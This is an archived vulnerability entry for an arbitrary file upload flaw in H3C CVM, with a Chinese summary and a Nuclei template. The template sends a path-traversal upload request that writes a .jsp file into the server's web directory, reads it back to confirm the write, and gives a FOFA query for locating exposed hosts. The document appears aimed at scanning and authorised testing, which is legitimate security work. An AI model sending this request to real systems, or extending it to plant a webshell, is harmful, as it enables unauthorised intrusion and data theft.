---
title: 'h3c-cvm-arbitrary-file-upload: H3C CVM - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H3C CVM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/XFS-06SJKYH5BnRCPTFpYuPdiJzEtjH25k5nz27yMGfe6ekn6HDAa9nNVSEREbv8ZpFZvjVIFw8x71dRYM2pT8N9EMQN_av66YExwg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/H3C%20CVM%20Arbitrary%20File%20Upload%20Vulnerability.go
- https://bbs.decoyit.com/thread-221-1-1.html
- https://s4e.io/tools/h3c-cvm-arbitrary-file-upload
- https://cn-sec.com/archives/1220937.html
- https://github.com/cqr-cryeye-forks/goby-pocs
---

# h3c-cvm-arbitrary-file-upload: H3C CVM - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XFS-06SJKYH5BnRCPTFpYuPdiJzEtjH25k5nz27yMGfe6ekn6HDAa9nNVSEREbv8ZpFZvjVIFw8x71dRYM2pT8N9EMQN_av66YExwg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C CVM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An H3C CVM vulnerability allows for arbitrary file uploads. This enables attackers to upload any files they choose, acquire webshells, manipulate server permissions, and access sensitive information.

## PoC

```yaml
id: h3c-cvm-arbitrary-file-upload

info:
  name: H3C CVM - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    An H3C CVM vulnerability allows for arbitrary file uploads. This enables attackers to upload any files they choose, acquire webshells, manipulate server permissions, and access sensitive information.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/h3c-cvm-fileupload.yaml
    - https://github.com/tr0uble-mAker/POC-bomber/blob/main/pocs/redteam/h3c_cvm_fileupload_2022.py
  metadata:
    verified: true
    max-request: 2
    fofa-query: server="H3C-CVM"
  tags: h3c,lfi,instrusive,file-upload,intrusive,vuln
variables:
  filename: "{{rand_base(5)}}"
  payload: "{{rand_base(8)}}"

http:
  - raw:
      - |
        POST /cas/fileUpload/upload?token=/../../../../../var/lib/tomcat8/webapps/cas/js/lib/buttons/{{filename}}.jsp&name=222" HTTP/1.1
        Host: {{Hostname}}
        Content-range: bytes 0-10/20
        Accept-Encoding: gzip, deflate

        {{payload}}
      - |
        GET /cas/js/lib/buttons/{{filename}}.jsp HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "{{payload}}"

      - type: word
        part: header
        words:
          - "Content-Type: text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ece2b16e7a366c67030b7b6fc9471641647adc3af8d2c164d3694854ae9ec455022100a73628cd38129f44a0a24e25914b7fe0be5cac048cf139c9e359e8dc8e18c507:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_h3c-cvm-arbitrary-file-upload-h3c-cvm-arbitrary-file-upload.yaml`](../../pocs/2025/2025_h3c-cvm-arbitrary-file-upload-h3c-cvm-arbitrary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/H3C%20CVM%20Arbitrary%20File%20Upload%20Vulnerability.go
- https://bbs.decoyit.com/thread-221-1-1.html
- https://s4e.io/tools/h3c-cvm-arbitrary-file-upload
- https://cn-sec.com/archives/1220937.html
- https://github.com/cqr-cryeye-forks/goby-pocs
